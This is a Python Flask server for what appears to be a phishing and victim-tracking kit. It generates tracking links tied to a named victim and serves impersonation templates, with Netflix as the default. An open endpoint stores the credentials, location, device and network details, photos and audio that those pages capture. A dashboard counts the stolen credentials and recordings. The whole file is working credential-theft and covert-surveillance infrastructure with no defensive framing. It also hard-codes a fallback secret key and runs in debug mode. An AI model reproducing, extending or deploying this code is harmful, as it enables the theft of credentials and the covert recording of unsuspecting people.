import os
import json
import uuid
import time
from datetime import datetime
from functools import wraps
from flask import Flask, render_template, request, jsonify, redirect, url_for, session, send_from_directory
from werkzeug.security import generate_password_hash, check_password_hash
from flask_cors import CORS

app = Flask(__name__, template_folder='templates')
app.secret_key = os.environ.get('SECRET_KEY', 'shadow-official-secret-key-2026')
CORS(app)

# Data storage paths
DATA_DIR = '/tmp/data'
USERS_FILE = os.path.join(DATA_DIR, 'users.json')
LINKS_FILE = os.path.join(DATA_DIR, 'links.json')
CAPTURES_FILE = os.path.join(DATA_DIR, 'captures.json')

def ensure_data_dir():
    if not os.path.exists(DATA_DIR):
        os.makedirs(DATA_DIR)

def load_json(filepath, default=None):
    ensure_data_dir()
    if default is None:
        default = []
    if os.path.exists(filepath):
        try:
            with open(filepath, 'r') as f:
                return json.load(f)
        except:
            return default
    return default

def save_json(filepath, data):
    ensure_data_dir()
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)

def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user_id' not in session:
            return redirect('/login')
        return f(*args, **kwargs)
    return decorated_function

def get_current_user():
    users = load_json(USERS_FILE, default=[])
    for u in users:
        if u.get('id') == session.get('user_id'):
            return u
    return None

# ========== ROUTES ==========

@app.route('/')
def index():
    if 'user_id' in session:
        return redirect('/dashboard')
    return redirect('/login')

@app.route('/login')
def login_page():
    return render_template('login.html')

@app.route('/dashboard')
@login_required
def dashboard_page():
    return render_template('dashboard.html')

@app.route('/t/<link_id>')
def track_link(link_id):
    links = load_json(LINKS_FILE, default=[])
    link = None
    for l in links:
        if l.get('id') == link_id:
            link = l
            break
    if not link:
        return "Link not found", 404
    if not link.get('active', True):
        return "This link has been paused", 403

    # Increment clicks
    link['clicks'] = link.get('clicks', 0) + 1
    link['last_click'] = datetime.now().isoformat()
    save_json(LINKS_FILE, links)

    template = link.get('template', 'netflix')
    return render_template(f'{template}.html', link_id=link_id)

# ========== API ROUTES ==========

@app.route('/api/register', methods=['POST'])
def api_register():
    data = request.get_json() or {}
    username = data.get('username', '').strip()
    password = data.get('password', '')

    if not username or not password:
        return jsonify({'success': False, 'message': 'Username and password required'})
    if len(password) < 4:
        return jsonify({'success': False, 'message': 'Password too short'})

    users = load_json(USERS_FILE, default=[])
    for u in users:
        if u['username'].lower() == username.lower():
            return jsonify({'success': False, 'message': 'Username already exists'})

    new_user = {
        'id': str(uuid.uuid4()),
        'username': username,
        'password': generate_password_hash(password),
        'created_at': datetime.now().isoformat(),
        'is_admin': False
    }
    users.append(new_user)
    save_json(USERS_FILE, users)
    return jsonify({'success': True, 'message': 'Account created'})

@app.route('/api/login', methods=['POST'])
def api_login():
    data = request.get_json() or {}
    username = data.get('username', '').strip()
    password = data.get('password', '')

    users = load_json(USERS_FILE, default=[])
    for u in users:
        if u['username'].lower() == username.lower():
            if check_password_hash(u['password'], password):
                session['user_id'] = u['id']
                return jsonify({'success': True, 'user': {'username': u['username'], 'is_admin': u.get('is_admin', False)}})
            break
    return jsonify({'success': False, 'message': 'Invalid credentials'})

@app.route('/api/logout', methods=['POST'])
def api_logout():
    session.clear()
    return jsonify({'success': True})

@app.route('/api/user')
def api_user():
    user = get_current_user()
    if user:
        return jsonify({'success': True, 'user': {'username': user['username'], 'is_admin': user.get('is_admin', False)}})
    return jsonify({'success': False})

@app.route('/api/generate-link', methods=['POST'])
@login_required
def api_generate_link():
    data = request.get_json() or {}
    template = data.get('template', 'netflix')
    title = data.get('title', 'Untitled')
    victim_name = data.get('victim_name', '')
    custom_dp = data.get('custom_dp', '')

    link_id = str(uuid.uuid4())[:12]
    base_url = request.host_url.rstrip('/')

    link = {
        'id': link_id,
        'template': template,
        'title': title,
        'victim_name': victim_name,
        'custom_dp': custom_dp,
        'tracking_url': f'{base_url}/t/{link_id}',
        'clicks': 0,
        'active': True,
        'created_at': datetime.now().isoformat(),
        'user_id': session.get('user_id')
    }

    links = load_json(LINKS_FILE, default=[])
    links.append(link)
    save_json(LINKS_FILE, links)

    return jsonify({'success': True, 'link': link})

@app.route('/api/links')
@login_required
def api_links():
    user = get_current_user()
    links = load_json(LINKS_FILE, default=[])
    user_links = [l for l in links if l.get('user_id') == session.get('user_id')]
    return jsonify({'success': True, 'links': user_links})

@app.route('/api/toggle-link/<link_id>', methods=['POST'])
@login_required
def api_toggle_link(link_id):
    links = load_json(LINKS_FILE, default=[])
    for l in links:
        if l.get('id') == link_id and l.get('user_id') == session.get('user_id'):
            l['active'] = not l.get('active', True)
            save_json(LINKS_FILE, links)
            return jsonify({'success': True})
    return jsonify({'success': False, 'message': 'Link not found'})

@app.route('/api/delete-link/<link_id>', methods=['DELETE'])
@login_required
def api_delete_link(link_id):
    links = load_json(LINKS_FILE, default=[])
    links = [l for l in links if not (l.get('id') == link_id and l.get('user_id') == session.get('user_id'))]
    save_json(LINKS_FILE, links)
    return jsonify({'success': True})

@app.route('/api/track/<link_id>', methods=['POST'])
def api_track(link_id):
    data = request.get_json() or {}

    capture = {
        'id': str(uuid.uuid4()),
        'link_id': link_id,
        'template': data.get('template', 'unknown'),
        'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
        'timestamp': datetime.now().isoformat(),
        'location': data.get('location', {}),
        'device_info': data.get('device_info', {}),
        'screen_info': data.get('screen_info', {}),
        'network_info': data.get('network_info', {}),
        'battery_info': data.get('battery_info', {}),
        'credentials': data.get('credentials', {}),
        'photos': data.get('photos', []),
        'audio': data.get('audio', None)
    }

    captures = load_json(CAPTURES_FILE, default=[])
    captures.append(capture)
    save_json(CAPTURES_FILE, captures)

    return jsonify({'success': True})

@app.route('/api/captures')
@login_required
def api_captures():
    captures = load_json(CAPTURES_FILE, default=[])
    user = get_current_user()
    links = load_json(LINKS_FILE, default=[])
    user_link_ids = {l['id'] for l in links if l.get('user_id') == session.get('user_id')}
    user_captures = [c for c in captures if c.get('link_id') in user_link_ids]
    return jsonify({'success': True, 'captures': user_captures})

@app.route('/api/stats')
@login_required
def api_stats():
    captures = load_json(CAPTURES_FILE, default=[])
    links = load_json(LINKS_FILE, default=[])
    user_link_ids = {l['id'] for l in links if l.get('user_id') == session.get('user_id')}
    user_captures = [c for c in captures if c.get('link_id') in user_link_ids]
    user_links = [l for l in links if l.get('user_id') == session.get('user_id')]

    total_photos = sum(len(c.get('photos', [])) for c in user_captures)
    total_creds = sum(1 for c in user_captures if c.get('credentials'))
    total_audio = sum(1 for c in user_captures if c.get('audio'))
    total_clicks = sum(l.get('clicks', 0) for l in user_links)
    active_links = sum(1 for l in user_links if l.get('active', True))

    today = datetime.now().strftime('%Y-%m-%d')
    today_captures = sum(1 for c in user_captures if c.get('timestamp', '').startswith(today))

    conversion_rate = round((len(user_captures) / total_clicks * 100), 1) if total_clicks > 0 else 0

    return jsonify({
        'success': True,
        'stats': {
            'total_photos': total_photos,
            'total_creds': total_creds,
            'total_audio': total_audio,
            'total_captures': len(user_captures),
            'active_links': active_links,
            'total_clicks': total_clicks,
            'today_captures': today_captures,
            'conversion_rate': conversion_rate
        }
    })

@app.route('/api/clear-captures', methods=['POST'])
@login_required
def api_clear_captures():
    links = load_json(LINKS_FILE, default=[])
    user_link_ids = {l['id'] for l in links if l.get('user_id') == session.get('user_id')}
    captures = load_json(CAPTURES_FILE, default=[])
    captures = [c for c in captures if c.get('link_id') not in user_link_ids]
    save_json(CAPTURES_FILE, captures)
    return jsonify({'success': True})

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)
